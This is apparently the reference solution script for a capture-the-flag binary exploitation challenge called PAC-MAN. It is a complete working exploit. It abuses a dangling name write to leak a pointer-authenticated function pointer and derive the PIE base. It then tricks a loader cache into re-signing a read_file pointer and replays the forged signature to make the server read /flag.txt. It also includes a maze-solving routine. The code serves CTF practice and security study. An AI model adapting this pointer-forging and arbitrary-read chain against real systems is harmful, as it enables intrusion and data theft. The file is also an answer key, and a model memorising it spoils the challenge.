#!/usr/bin/env python3
"""
PAC-MAN reference solution.

Chain:
  import #1  window A : leak gs->load (signed import_game_impl) -> strip -> PIE base
             window B : plant gs->filename="/flag.txt", gs->load=&read_file (raw)
                        cache_loader() then re-signs it: SIG = pac_sign(read_file, h("/flag.txt"))
             window C : read back gs->load == SIG
  import #2  window A : plant gs->filename="/flag.txt", gs->load=SIG
                        call site autia(SIG, h("/flag.txt")) == read_file, calls read_file("/flag.txt")
                        parse fails -> server prints "bad maze format:\n<FLAG>"

Offsets come from the unstripped build (out/pacman); strip does not move code, so
they apply to the deployed stripped binary too. Override with IMPORT_OFF/READ_OFF.
"""
import os
import re
import socket
import struct
import sys
from collections import deque

HOST = os.environ.get("HOST", "127.0.0.1")
PORT = int(os.environ.get("PORT", "1337"))
IMPORT_OFF = int(os.environ.get("IMPORT_OFF", "0x2810"), 0)
READ_OFF = int(os.environ.get("READ_OFF", "0x2330"), 0)
TARGET = os.environ.get("TARGET", "/flag.txt")  # file the read primitive aims at

COLS, ROWS, MW, MH = 25, 13, 12, 6
PAC_MASK = (1 << 48) - 1


def p64(x):
    return struct.pack("<Q", x)


class Tube:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port))
        self.buf = b""

    def recv_until(self, tok, timeout=30):
        tok = tok if isinstance(tok, bytes) else tok.encode()
        self.s.settimeout(timeout)
        while tok not in self.buf:
            d = self.s.recv(4096)
            if not d:
                raise EOFError(f"closed waiting for {tok!r}; tail={self.buf[-200:]!r}")
            self.buf += d
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def send(self, data):
        self.s.sendall(data if isinstance(data, bytes) else data.encode())


def unescape(s):
    """Invert the server's escape(): printable bytes verbatim, others as \\xHH."""
    out = bytearray()
    i = 0
    while i < len(s):
        if s[i : i + 2] == b"\\x":
            out.append(int(s[i + 2 : i + 4], 16))
            i += 4
        else:
            out.append(s[i])
            i += 1
    return bytes(out)


def leak_load(t):
    """Send `info`, return gs->load (the 8 bytes aliased at player.name[0x18:0x20])."""
    t.send("info\n")
    t.recv_until(b"name : ")        # skip any interleaved worker output / leftover line
    line = t.recv_until(b"\n", 10)[:-1]
    raw = unescape(line).ljust(0x20, b"\0")  # escape() trims trailing NULs
    t.recv_until(b"games:", 10)
    return int.from_bytes(raw[0x18:0x20], "little")


def plant(t, filename, ptr):
    """Overwrite gs->filename and gs->load via the dangling `name` write."""
    payload = filename.encode().ljust(0x18, b"\0") + p64(ptr)
    assert len(payload) == 0x20
    t.send(b"name 32\n" + payload)
    t.recv_until(b"ok\n", 10)


def clear_maze(t, board_text):
    """BFS the rendered board and eat every dot so the game ends (MAZE CLEARED)."""
    rows = [l for l in board_text.split(b"\n") if len(l) == COLS][-ROWS:]
    grid = [bytearray(r) for r in rows]
    (px, py),  = [(x, y) for y in range(ROWS) for x in range(COLS) if grid[y][x] == ord("C")]
    grid[py][px] = ord(" ")
    dirs = {"w": (0, -1), "d": (1, 0), "s": (0, 1), "a": (-1, 0)}
    moves = ""
    while any(c in b".o" for row in grid for c in bytes(row)):
        prev, q, goal = {(px, py): None}, deque([(px, py)]), None
        while q:
            x, y = q.popleft()
            if grid[y][x] in b".o":
                goal = (x, y)
                break
            for k, (dx, dy) in dirs.items():
                n = (x + 2 * dx, y + 2 * dy)
                if grid[y + dy][x + dx] != ord("#") and n not in prev:
                    prev[n] = ((x, y), k)
                    q.append(n)
        if goal is None:
            break
        path, n = "", goal
        while prev[n]:
            n, k = prev[n]
            path = k + path
        moves += path
        px, py = goal
        grid[py][px] = ord(" ")
    t.send(moves + "\n")
    t.recv_until(b"MAZE CLEARED", 20)


def main():
    t = Tube(HOST, PORT)
    t.recv_until(b"\n> ")

    board = t.recv_until(b"\n> ") if False else None
    t.send("new\n")
    board = t.recv_until(b"\n> ")
    t.send("export\n")
    name = re.search(rb"\./maze-[0-9a-f]{8}", t.recv_until(b"\n> ")).group(0).decode()
    print(f"[*] exported {name}")
    clear_maze(t, board)
    t.recv_until(b"\n> ")

    # ---- import #1: leak, plant, read back the re-signed read_file ----
    t.send(f"import {name}\n")
    t.recv_until(b"[import] loading ")            # window A opens
    signed_impl = leak_load(t)
    base = (signed_impl & PAC_MASK) - IMPORT_OFF
    read_file = base + READ_OFF
    print(f"[*] leak gs->load      = {signed_impl:#018x}")
    print(f"[*] PIE base           = {base:#x}")
    print(f"[*] &read_file         = {read_file:#x}")
    if base & 0xFFF:
        print("[!] base not page-aligned -- offsets wrong?", file=sys.stderr)

    t.recv_until(b"warming up loader cache")      # window B opens
    plant(t, TARGET, read_file)                   # cache_loader signs read_file for h(TARGET)

    t.recv_until(b"loader cached")                # window C opens
    sig = leak_load(t)
    print(f"[*] SIG=pac(read_file) = {sig:#018x}")
    t.recv_until(b"[import] done")

    # ---- import #2: plant SIG + /flag.txt so the call site runs read_file("/flag.txt") ----
    t.send(f"import {name}\n")
    t.recv_until(b"[import] loading ")            # window A opens
    plant(t, TARGET, sig)

    out = t.recv_until(b"warming up loader cache", 20).decode(errors="replace")
    m = re.search(r"bad maze format:\n(.*)", out)
    flag = re.search(r"[A-Za-z0-9_]+\{[^}]*\}", out)
    if flag:
        print(f"\n[+] FLAG: {flag.group(0)}")
    elif m:
        print(f"\n[+] file contents:\n{m.group(1)}")
    else:
        print("\n[-] no flag; server said:\n" + out, file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
